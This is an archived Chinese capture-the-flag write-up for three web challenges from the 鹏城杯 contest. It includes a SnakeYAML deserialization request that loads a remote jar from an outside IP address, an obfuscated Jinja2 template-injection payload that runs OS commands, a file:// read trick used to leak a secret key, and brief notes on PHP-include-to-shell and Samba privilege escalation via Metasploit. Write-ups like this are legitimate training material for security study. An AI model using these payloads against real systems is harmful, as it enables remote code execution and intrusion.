---
title: 鹏城杯 wp→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/q21l4TNA-
published_at: '2022-07-15'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
- Web安全
summary: DSCTF webwriteup
license: 版权归原作者所有
content_hash: sha256:15e8c77079d1308da1434f9a8908bc4c44a49c6ba95a5385d38b48959f3e72bc
---

> **原文标题**：鹏城杯 wp→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/q21l4TNA->
> **发布日期**：2022-07-15 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# easy_yaml

```
POST /load/%3b1 HTTP/1.1
Host: 39.105.38.203:30003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:47.0) Gecko/20100101 Firefox/47.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 236

persondata=!!Person
address: {ext: !!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://1.15.67.142:8888/3.jar"]
  ]]
], isValid: true, street: '1'}
age: '1'
isLogin: true
username: '1'
```

shiro权限绕过一个个试。然后加载远程jar

执行命令没反应。直接读flag

![image-20220715101744516](https://c.img.dasctf.com/images/2022715/1657869568821-36444386-ea3e-4882-9b0d-c2cb67f1c33f.png)

![image-20220715102358380](https://c.img.dasctf.com/images/2022715/1657869572022-f6f3b2e1-c1fb-4f26-adbc-6ac45a0b1bc4.png)

# Pingpingping

```
%0afile:///app/app.py
读源码
/proc/self/cmdline
读secret_key
secret_key伪造ssti

{% print(url_for["__glo""bals__"])["__g""etitem__"]("o""s")["p""open"](url_for["__glo""bals__"]["requ""est"]["args"]["g""et"]("guoke"))["re""ad"]() %}
```

![image-20220715150816767](https://c.img.dasctf.com/images/2022715/1657869574477-ff296b19-c378-45e0-9d58-a2d30db9d9cc.png)

![image-20220715150830414](https://c.img.dasctf.com/images/2022715/1657869577070-4d475764-c790-4847-a94f-e0d0d2635e9b.png)

# easy_tou

https://github.com/wupco/PHP_INCLUDE_TO_SHELL_CHAR_DICT

拿个shell。dpkg发现装了samba

弹个msf出来。代理挂上。exp一个个试

![image-20220715165218262](https://c.img.dasctf.com/images/2022715/1657875140373-eef88e7c-3692-47e3-af0f-f56bcc8ed9e3.png)

![image-20220715165226600](https://c.img.dasctf.com/images/2022715/1657875147387-70f79f77-f9c2-4e6e-a336-f6926ca42c56.png)

再弹个root的shell回来。metpreter直接列目录读文件

![image-20220715165414141](https://c.img.dasctf.com/images/2022715/1657875255224-972f5543-b27b-4da5-96bb-699c6687628e.png)

下一篇：
[鹏城杯 wp→](https://guokeya.github.io/post/4juNLbe0v/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
